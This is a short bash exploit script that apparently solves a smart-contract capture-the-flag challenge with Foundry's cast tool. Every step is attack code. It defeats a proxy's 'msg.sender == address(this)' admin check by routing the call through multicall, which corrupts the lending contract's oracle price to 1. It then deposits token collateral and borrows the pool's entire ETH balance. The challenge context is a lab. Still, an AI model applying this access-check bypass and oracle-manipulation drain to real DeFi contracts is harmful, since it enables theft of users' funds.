#!/usr/bin/env bash
set -euo pipefail

if [[ $# -ne 3 ]]; then
    echo "usage: $0 <RPC_URL> <PRIVATE_KEY> <SETUP_ADDRESS>" >&2
    exit 1
fi

RPC_URL=$1
PRIVATE_KEY=$2
SETUP=$3

# Kali may have an unrelated Python executable called `cast`, so prefer the
# Foundry binary at its standard local installation path.
if [[ -x "$HOME/.config/.foundry/bin/cast" ]]; then
    CAST="$HOME/.config/.foundry/bin/cast"
else
    CAST=$(command -v cast)
fi

TOKEN=$($CAST call "$SETUP" 'token()(address)' --rpc-url "$RPC_URL")
PROXY=$($CAST call "$SETUP" 'proxy()(address)' --rpc-url "$RPC_URL")
LENDING=$($CAST call "$SETUP" 'lending()(address)' --rpc-url "$RPC_URL")

echo "[*] token:   $TOKEN"
echo "[*] proxy:   $PROXY"
echo "[*] lending: $LENDING"

# Bypass setPendingAdmin's `msg.sender == address(this)` check. multicall calls
# the proxy externally from the proxy, making msg.sender == address(proxy).
INNER=$($CAST calldata 'setPendingAdmin(address)' \
    0x0000000000000000000000000000000000000001)
$CAST send "$PROXY" 'multicall(bytes[])' "[$INNER]" \
    --private-key "$PRIVATE_KEY" --rpc-url "$RPC_URL" >/dev/null

PRICE=$($CAST call "$LENDING" 'getOraclePrice()(uint256)' --rpc-url "$RPC_URL")
[[ "$PRICE" == "1" ]] || { echo "oracle corruption failed: price=$PRICE" >&2; exit 1; }
echo "[+] delegated oracle price: $PRICE"

POOL_BALANCE=$($CAST balance "$LENDING" --rpc-url "$RPC_URL")
COLLATERAL=$(python3 - "$POOL_BALANCE" <<'PY'
import sys
b = int(sys.argv[1])
d = 100 * 10**18
print((b * 150 + d - 1) // d)
PY
)

echo "[*] pool balance: $POOL_BALANCE wei"
echo "[*] required collateral: $COLLATERAL base units of TKG"

# The player already owns much more than this (75 units for an exact 50 ETH
# pool), so the unrestricted mint() bug is not even needed here.
$CAST send "$TOKEN" 'approve(address,uint256)' "$LENDING" "$COLLATERAL" \
    --private-key "$PRIVATE_KEY" --rpc-url "$RPC_URL" >/dev/null
$CAST send "$LENDING" 'depositToken(uint256)' "$COLLATERAL" \
    --private-key "$PRIVATE_KEY" --rpc-url "$RPC_URL" >/dev/null
$CAST send "$LENDING" 'borrowETH(uint256)' "$POOL_BALANCE" \
    --private-key "$PRIVATE_KEY" --rpc-url "$RPC_URL" >/dev/null

SOLVED=$($CAST call "$SETUP" 'isSolved()(bool)' --rpc-url "$RPC_URL")
echo "[+] isSolved: $SOLVED"
[[ "$SOLVED" == "true" ]]
